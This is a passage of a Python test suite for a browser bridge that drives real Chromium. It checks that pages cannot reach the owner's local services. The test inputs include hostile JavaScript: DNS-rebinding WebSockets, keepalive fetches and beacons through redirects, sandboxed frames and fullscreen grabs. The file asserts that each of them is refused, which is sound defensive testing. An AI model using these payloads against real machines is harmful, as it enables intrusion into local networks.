    reaches the service, and the slow server is never even asked."""
    port4, _ = service
    _Pages.slow.clear()
    slow = json.dumps(real_chrome.replace("/start", f"/slow-redirect?svc={port4}"))
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    said = operate(home, user_home, "host.browser.evaluate", {"expression": KEEPALIVE_JS % slow, "snapshot": False})
    operate(home, user_home, "host.browser.evaluate", {"expression": PING_JS % slow, "snapshot": False})
    time.sleep(SLOW_SECONDS + 2.0)
    assert _Service.hits == [], (said["value"], _Pages.slow)
    assert _Pages.slow == [], said["value"]
    # the browser's own `ping` is failed at its request also without the page's refusals
    monkeypatch.setattr(hostchrome, "REFUSE_JS", "void 0", raising=False)
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    operate(home, user_home, "host.browser.evaluate", {"expression": PING_JS % slow, "snapshot": False})
    time.sleep(1.0)
    assert _Pages.slow == []


@pytest.mark.parametrize("refusals", ["page", "blocked"])
def test_no_websocket_of_the_real_tab_connects_anywhere_in_the_real_chrome(
    home: Home,
    user_home: Path,
    real_chrome: str,
    service: tuple[int, int],
    *,
    monkeypatch: pytest.MonkeyPatch,
    refusals: str,
) -> None:
    """Review 2 of #1044 at aab3c99, defect 2, in real headless Chromium: a WebSocket to a name the system resolves
    elsewhere and the browser to this computer (`rebind.test`). The protocol names no address a WebSocket connected to
    and `Fetch` does not pause it: at aab3c99 its handshake reached the owner's local service. Now no WebSocket
    connects in the tab: the page cannot make one (`REFUSE_JS`), and without that refusal (`blocked`) the document's
    policy (`NO_SOCKETS`) makes the browser refuse it before it connects."""
    port4, _ = service
    if refusals == "blocked":
        monkeypatch.setattr(hostchrome, "REFUSE_JS", "void 0", raising=False)
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    opening = (
        "new Promise((resolve) => { try {"
        f" const socket = new WebSocket('ws://rebind.test:{port4}/socket');"
        " socket.onopen = () => resolve('open'); socket.onerror = () => resolve('error');"
        " setTimeout(() => resolve('waited'), 1500); } catch (error) { resolve('refused'); } })"
    )
    try:
        outcome = operate(home, user_home, "host.browser.evaluate", {"expression": opening, "snapshot": False})["value"]
    except Unavailable as error:
        outcome = error.reason
    time.sleep(0.5)
    assert _Service.hits == [], outcome
    assert outcome in (('"refused"',) if refusals == "page" else ('"error"', "failed")), outcome


def test_a_document_from_this_computers_own_address_in_its_network_never_runs_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 2 of #1044 at aab3c99, defect 3, in real headless Chromium: `lan.test`, which the system resolves to a
    public address and the browser to this computer's own address in its network. At aab3c99 only a document from the
    loopback was failed at its response: this one was shown and its script ran. Now a document from another address
    space than `Public` while the system resolved only public addresses is failed at its response, the operation
    fails and the tab is closed: its script never runs."""
    lan = _lan()
    if lan is None:
        pytest.skip("this computer has no address of its own in a private network")
    server = http.server.ThreadingHTTPServer((lan, 0), _Pages)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    _Pages.lan.clear()
    try:
        url = f"http://lan.test:{server.server_address[1]}/lan-page"
        try:
            outcome: Any = operate(home, user_home, "host.browser.navigate", {"url": url, "snapshot": False})["ok"]
        except Unavailable as error:
            outcome = error.reason
        time.sleep(1.0)
    finally:
        server.shutdown()
        server.server_close()
    assert (outcome, _Pages.lan) == ("failed", ["/lan-page"])
    assert not (home.path / hostchrome.TAB_FILE).exists()


def test_navigate_waits_for_the_tabs_own_load_not_a_frames_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 2 of #1044 at aab3c99, defect 4, in real headless Chromium: a page whose cross-site frame (a process and
    a protocol session of its own) loads at once while the page's own load waits for a late image, and whose button
    "Late" appears only at its own load. At aab3c99 the frame's load ended the `navigate`: the answer lacked the
    button. Now only the tab's own session's load counts."""
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", "/late-load")})
    assert '- button "Late"' in page["snapshot"], page["snapshot"]


def test_a_sandboxed_srcdoc_frame_reaches_nothing_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str, service: tuple[int, int]
) -> None:
    """Review 2 of #1044 at a349734, defect 1, in real headless Chromium: a sandboxed `srcdoc` frame, which Chromium
    starts in a process of its own without waiting for the bridge, reads the owner's local service and sends a request
    kept alive and a beacon to a server whose redirect leads there. At a349734 its first requests were paused by
    nothing and its script ran without `REFUSE_JS`: the service was reached. Now its requests are seen through the
    browser's own session and every one of them is failed: 20 navigations, nothing reaches the service or the slow
    server."""
    port4, _ = service
    _Pages.slow.clear()
    sandboxed = real_chrome.replace("/start", f"/sandboxed?svc={port4}")
    for _ in range(20):
        assert operate(home, user_home, "host.browser.navigate", {"url": sandboxed, "snapshot": False})["ok"] is True
    time.sleep(SLOW_SECONDS + 2.0)
    assert (_Service.hits, _Pages.slow) == ([], [])


@pytest.mark.parametrize("button", ["Open", "Write"])
def test_a_window_the_tab_opens_sends_nothing_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str, service: tuple[int, int], button: str
) -> None:
    """Review 2 of #1044 at a349734, defect 2, in real headless Chromium: a clicked handler opens a window - with
    `window.open`, or `document.open` with three arguments - and sends a request kept alive from that window's own
    `fetch`, a document without `REFUSE_JS` (the browser attributes the request to the tab's own frame). At a349734 it
    reached the slow server and its redirect the owner's local service, the click answered `ok`. Now both answer
    `null` in the tab: no window, no request."""
    port4, _ = service
    _Pages.slow.clear()
    opening = real_chrome.replace("/start", f"/opening?svc={port4}")
    page = operate(home, user_home, "host.browser.navigate", {"url": opening})
    operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], f'- button "{button}"')})
    time.sleep(SLOW_SECONDS + 2.0)
    assert (_Service.hits, _Pages.slow) == ([], [])
    nulls = "[window.open('about:blank') === null, document.open('about:blank', 'x', '') === null]"
    assert operate(home, user_home, "host.browser.evaluate", {"expression": nulls})["value"] == "[true, true]"


def test_a_page_with_requests_in_flight_keeps_working_across_operations_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 2 of #1044 at a349734, defect 3, in real headless Chromium: an ordinary page whose `fetch` and
    `XMLHttpRequest` answer 1.5 s after its load, with a long poll. At a349734 the end of the operation waited for every
    request (Chromium reports nothing of those cancelled with the page), closed the tab and forgot its address: the next
    snapshot was empty. Now only a `fetch` is waited for, and a tab closed because one did not end keeps its address and
    what the session saw: the next snapshot and click work on the page, opened again."""
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", "/late-requests")})
    assert page["title"] == "late requests"
    again = operate(home, user_home, "host.browser.snapshot", {})
    assert again["title"] == "late requests", again
    assert again["snapshot"] == page["snapshot"]
    clicked = operate(home, user_home, "host.browser.click", {"target": _ref(again["snapshot"], '- button "Keep"')})
    assert clicked["ok"] is True, clicked
    time.sleep(0.5)
    assert _Pages.chosen == ["/act?what=keep"]


def test_a_page_through_a_proxy_opens_in_the_real_chrome(home: Home, user_home: Path, proxied_chrome: str) -> None:
    """Review 2 of #1044 at a349734, defect 4, in real headless Chromium behind a forward proxy: the browser reports the
    address space `Unknown` for a response through a proxy. At a349734 that counted as a mismatch for a name the system
    resolves to public addresses only: every public page failed. Now only the loopback and a local network count; the
    response's own address is the proxy's."""
    found = operate(home, user_home, "host.browser.navigate", {"url": proxied_chrome})
    assert (found["ok"], found["title"]) == (True, "Start"), found
    assert "public.test" in _Proxy.hosts


def test_the_pages_assignments_in_strict_mode_work_and_the_refusals_hold_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str, service: tuple[int, int]
) -> None:
    """Review 2 of #1044 at a349734, defect 5, in real headless Chromium: at a349734 the replacements of `REFUSE_JS`
    were read-only, so a page that assigns its own `fetch`, `WebSocket`, `sendBeacon` or `open` in strict mode threw.
    Now they are writable (and still not configurable): the assignments work, and a request kept alive through the
    page's own `fetch` - which can only call the bridge's - is refused all the same."""
    port4, _ = service
    _Pages.slow.clear()
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    slow = json.dumps(real_chrome.replace("/start", f"/slow-redirect?svc={port4}"))
    assigning = (
        "(() => { 'use strict'; const before = window.fetch;"
        " window.fetch = function (input, init) { return before(input, init); };"
        " window.WebSocket = window.WebSocket; window.open = window.open; navigator.sendBeacon = navigator.sendBeacon;"
        f" window.fetch({slow}, {{keepalive: true, mode: 'no-cors'}}).catch(() => 0);"
        " return [Object.getOwnPropertyDescriptor(window, 'fetch').configurable, navigator.sendBeacon('/x', 'x')]; })()"
    )
    found = operate(home, user_home, "host.browser.evaluate", {"expression": assigning, "snapshot": False})
    assert (found["ok"], found.get("value")) == (True, "[false, false]"), found
    time.sleep(1.0)
    assert _Pages.slow == []


@pytest.mark.parametrize("kind", ["real_chrome", "windowed_chrome"])
@pytest.mark.parametrize(
    "case",
    [
        ("Alpha", "x", ["/chosen?buttonclick"]),
        ("Beta", "x", ["/chosen?keypress"]),
        ("Gamma", "x", None),
        ("Mail", "not an address", None),
        ("Phi", "x", None),
    ],
    ids=["Alpha", "Beta", "Gamma", "Mail", "Phi"],
)
def test_an_enter_the_page_takes_over_is_ok_and_one_the_browser_refuses_is_not(
    home: Home, user_home: Path, request: pytest.FixtureRequest, kind: str, case: tuple[str, str, Any]
) -> None:
    """Review 2 of #1044 at d08ad41, defect 1, in a headless and a windowed Chromium: the page takes the Enter over
    itself - in the click the Enter makes on the form's submit button (`Alpha`) or in the field's `keypress`
    (`Beta`) - and acts. At d08ad41 the bridge answered `the form was not sent although the Enter arrived`, and a
    session would type again and send twice. Now such an Enter is `ok`; a form the browser does not send - a required
    field empty (`Gamma`), an invalid address (`Mail`), a disabled submit button (`Phi`) - is still refused."""
    field, text, sent = case
    url = str(request.getfixturevalue(kind)).replace("/start", "/handled")
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": url})
    typing = {"target": _ref(page["snapshot"], f'- textbox "{field}"'), "text": text, "submit": True}
    typed = operate(home, user_home, "host.browser.type", typing)
    time.sleep(0.5)
    if sent is None:
        assert (typed["ok"], typed.get("error"), _Pages.chosen) == (False, hostchrome.UNSUBMITTED, []), typed
    else:
        assert (typed["ok"], typed.get("error"), _Pages.chosen) == (True, None, sent), typed


FRAMES_JS = """new Promise((resolve) => {
  const port = location.port, made = (src) => { const f = document.createElement('iframe'); f.src = src;
    document.body.append(f); return f; };
  const moving = made(%s), other = made('http://other.test:' + port + '/frame-quick');
  moving.onload = () => { moving.onload = () => setTimeout(() => resolve('moved'), 800); moving.src = %s; };
})"""
"""Two frames of the tab; once the first has loaded it navigates to another site (Review 2 of #1044 at d08ad41,
defect 2)."""


@pytest.mark.parametrize("move", ["back to the tab's site", "to another frame's site"])
def test_a_frame_that_moves_to_a_site_the_tab_shows_loads_its_page_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str, move: str
) -> None:
    """Review 2 of #1044 at d08ad41, defect 2, in real headless Chromium: a cross-site frame that navigates back to the
    tab's own site moves back into the tab's process; the requests of the page it loads are then paused by the
    browser's own session only. At d08ad41 every one of them was failed - the image and the `fetch` of the frame's page
    never reached the site. Now a request of a frame the bridge attached waiting is judged with every check: they reach
    the site. A same-site frame that navigates to another site gets a process and a session of its own; it loaded at
    d08ad41 already and stays a guard here."""
    port = real_chrome.split(":")[2].split("/", maxsplit=1)[0]
    first, then = (
        (f"http://other.test:{port}/frame-quick", f"http://{HOST}:{port}/frame-back")
        if move == "back to the tab's site"
        else (f"http://{HOST}:{port}/frame-quick", f"http://other.test:{port}/frame-back")
    )
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    _Pages.chosen.clear()
    moving = FRAMES_JS % (json.dumps(first), json.dumps(then))
    assert operate(home, user_home, "host.browser.evaluate", {"expression": moving, "snapshot": False})["ok"] is True
    assert {"/act?what=image", "/act?what=fetch"} <= set(_Pages.chosen), _Pages.chosen


def _window_state(user_home: Path, target: str) -> str:
    """The state of the window of a tab of the real Chromium (`normal`, `fullscreen`, ...), from its own endpoint."""
    port, path = (user_home / hostchrome.ACTIVE_PORT).read_text().split("\n")[:2]
    with connect(f"ws://127.0.0.1:{port}{path}", origin=None, **NO_PROXY) as owner:
        owner.send(json.dumps({"id": 1, "method": "Browser.getWindowForTarget", "params": {"targetId": target}}))
        return str(json.loads(owner.recv(timeout=5.0))["result"]["bounds"]["windowState"])


def test_a_page_takes_no_fullscreen_and_no_lock_in_a_windowed_chrome(
    home: Home, user_home: Path, windowed_chrome: str
) -> None:
    """Review 2 of #1044 at d08ad41, defect 3, in a windowed Chromium: a clicked button asks for fullscreen, a keyboard
    lock and a pointer lock. At d08ad41 the bridge's window went fullscreen. Now the permissions policy denies all three
    and `REFUSE_JS` rejects them: the window stays as it was."""
    page = operate(home, user_home, "host.browser.navigate", {"url": windowed_chrome.replace("/start", "/fullscreen")})
    target = str(json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"])
    clicked = operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], '- button "Big"')})
    time.sleep(1.0)
    assert clicked["ok"] is True, clicked
    assert clicked["title"] == "refused,refused,refused", clicked
    assert _window_state(user_home, target) == "normal"


OWNER_MARGIN = 0.75
"""How much later than the same page opened with nothing paused (measured in the same test) an owner's tab opened
while an operation runs may ask its site first (Review 2 of #1044 at 3ffb8b6, defect 1; Review 1 pass 22 at b6b1699:
relative, since the page's own load time depends on the machine). It covers the bridge's own work for a new tab
(attach, resume, the paused request) on a slow runner under coverage - 0.29 s on a hosted runner (platform-runner run
49291998056), where 0.1 failed - and stays well below every stall it guards against: a bridge that does not read while
it waits holds the tab for most of `OWNER_SETTLE` (`type`), 3 s (`first own lookup`) or 12 s (`navigate`)."""
OWNER_SETTLE = 2.0
"""The settling waits of a `type` in this test, longer than `hostchrome.SETTLE_SECONDS` (0.5 s), so a bridge that
sleeps through them would hold the owner's new tab far longer than `OWNER_MARGIN` instead of about as long."""
OWNER_OPEN = 1.0
"""When the owner's new tab opens into a `type` of this test: inside its first settling wait (`OWNER_SETTLE`), not
0.15 s into it, before that wait - then a sleeping bridge held it only about `STILL_SECONDS` and escaped the margin in
some runs (Review 2 of #1171 at 002ab9b)."""
OWNER_GAP = 0.3
"""The longest pause an owner's tab already open may make in asking its site every 50 ms while an operation runs."""


def _first_beat(user_home: Path, url: str, tag: str) -> float:
    """Open an owner's page that asks its site (`BEAT`) and wait for its first request (tagged `tag`): how long after
    it was asked for."""
    asked = _open_owner_tab(user_home, url)
    until = time.monotonic() + 10
    while True:
        beats = [at for found, at in list(_Pages.beats) if found == tag]
        if beats:
            return beats[0] - asked
        assert time.monotonic() < until, f"the owner's page {tag} never asked its site"
        time.sleep(0.005)


def _open_owner_tab(user_home: Path, url: str) -> float:
    """Open a page of the owner's in the real Chromium at `url`, in a window of its own so it stays shown (a hidden
    tab's timers are slowed by the browser itself), through a connection of its own to the browser's endpoint as
    another program of the owner's would: when it was asked for."""
    port, path = (user_home / hostchrome.ACTIVE_PORT).read_text().split("\n")[:2]
    asked = time.monotonic()
    with connect(f"ws://127.0.0.1:{port}{path}", origin=None, **NO_PROXY) as owner:
        made = {"id": 1, "method": "Target.createTarget", "params": {"url": url, "newWindow": True}}
        owner.send(json.dumps(made))
        assert "targetId" in json.loads(owner.recv(timeout=5.0))["result"]
    return asked


def _slow_first_own_lookup(patch: pytest.MonkeyPatch) -> float:
    """This computer's own addresses never found yet, and their lookup takes 3 s (Review 1 pass 21 of #1044 at
    0cb6abb); the owner's tab opens 0.5 s into the operation (answered)."""
    finding = hostchrome._find_own

    def slowly() -> None:
        time.sleep(3.0)
        finding()

    patch.setattr(hostchrome, "_find_own", slowly)
    patch.setitem(hostchrome._own, "at", -hostchrome.OWN_SECONDS)
    patch.setitem(hostchrome._own, "asking", None)
    return 0.5


@pytest.mark.timing  # wall-clock bounds (CONTRIBUTING: `timing`)
@pytest.mark.parametrize("kind", ["real_chrome", "windowed_chrome"])
@pytest.mark.parametrize("action", ["type", "navigate", "first own lookup"])
def test_the_owners_tabs_run_on_while_the_bridge_is_busy_in_the_real_chrome(
    home: Home, user_home: Path, request: pytest.FixtureRequest, kind: str, action: str
) -> None:
    """Review 2 of #1044 at 3ffb8b6, defect 1, in a headless and a windowed Chromium: while an operation runs, every new
    page of the browser and every request of the browser passes the bridge first; the owner's go on only when the
    bridge reads the browser's messages. At 3ffb8b6 the bridge did not read while it slept (a click's or a typed
    Enter's settling) or while the system resolved a name of its tab's requests: an owner's tab opened 0.15 s into a
    `type` with `submit` stood still for about a second, one opened during a `navigate` to a page with images of four
    names whose lookups take 3 s each for about 12 s, and a tab already open paused as long. Now the bridge keeps
    reading while it waits and resolves names in threads of its own, at most `RESOLVE_SECONDS` each (a name not resolved
    by then fails its request): the new tab asks its site within `OWNER_MARGIN` of the same page opened with nothing
    paused (measured just before; in the `type` it opens `OWNER_OPEN` into it, inside the first of its settling waits,
    which are lengthened to `OWNER_SETTLE`), the open one never
    pauses longer than `OWNER_GAP`, and the `navigate` ends without waiting for the four lookups. Review 1 pass 21 at
    0cb6abb: the first lookup of this computer's own addresses (`first own lookup`: 3 s, reached when the four names
    resolve to a public address at once) ran in place while the requests were paused - an owner's tab opened 0.5 s into
    that first operation waited for it; now the operation finds them before it pauses anything."""
    base = str(request.getfixturevalue(kind))
    patch = cast(pytest.MonkeyPatch, request.getfixturevalue("monkeypatch"))

    def slow(host: str) -> list[str]:
        if host.startswith("slow") and action == "first own lookup":
            return ["203.0.113.40"]
        if host.startswith("slow"):
            time.sleep(3.0)
        return list(NAMES.get(host, []))

    patch.setattr(hostchrome, "resolve", slow)
    delay = _slow_first_own_lookup(patch) if action == "first own lookup" else 0.15
    if action == "type":
        page = operate(home, user_home, "host.browser.navigate", {"url": base.replace("/start", "/handled")})
        params: Json = {"target": _ref(page["snapshot"], '- textbox "Alpha"'), "text": "x", "submit": True}
        op_type = "host.browser.type"
        patch.setattr(hostchrome, "SETTLE_SECONDS", OWNER_SETTLE)  # a stall far above `OWNER_MARGIN`
        delay = OWNER_OPEN  # inside the first settling wait, not before it
    else:
        params = {"url": base.replace("/start", "/names-of-slow-lookups"), "snapshot": False}
        op_type = "host.browser.navigate"
    _Pages.beats.clear()  # also the beats of an earlier test's pages
    _first_beat(user_home, base.replace("/start", "/beat?open"), "open")
    baseline = _first_beat(user_home, base.replace("/start", "/beat?base"), "base")  # nothing paused
    opened: list[float] = []
    fresh = base.replace("/start", "/beat?new")
    later = threading.Timer(delay, lambda: opened.append(_open_owner_tab(user_home, fresh)))
    _Pages.beats.clear()
    started = time.monotonic()
    later.start()
    answer = operate(home, user_home, op_type, params)
    ended = time.monotonic()
    later.join()
    time.sleep(0.5)
    beats = list(_Pages.beats)
    new = [at for tag, at in beats if tag == "new"]
    open_beats = [started, *(at for tag, at in beats if tag == "open" and started <= at <= ended), ended]
    first = new[0] - opened[0] if new and opened else float("inf")
    gap = max(after - before for before, after in itertools.pairwise(open_beats))
    took = ended - started
    measured = (
        f"{kind} {action}: operation {took:.2f} s, new tab first {first:.3f} s"
        f" (nothing paused {baseline:.3f} s), open tab gap {gap:.3f} s"
    )
    print("MEASURED", measured)
    assert answer["ok"] is True, answer
    assert first < baseline + OWNER_MARGIN, measured
    assert gap < OWNER_GAP, measured
    if action == "navigate":
        assert ended - started < hostchrome.RESOLVE_SECONDS + 3.0, measured  # never the four lookups one by one
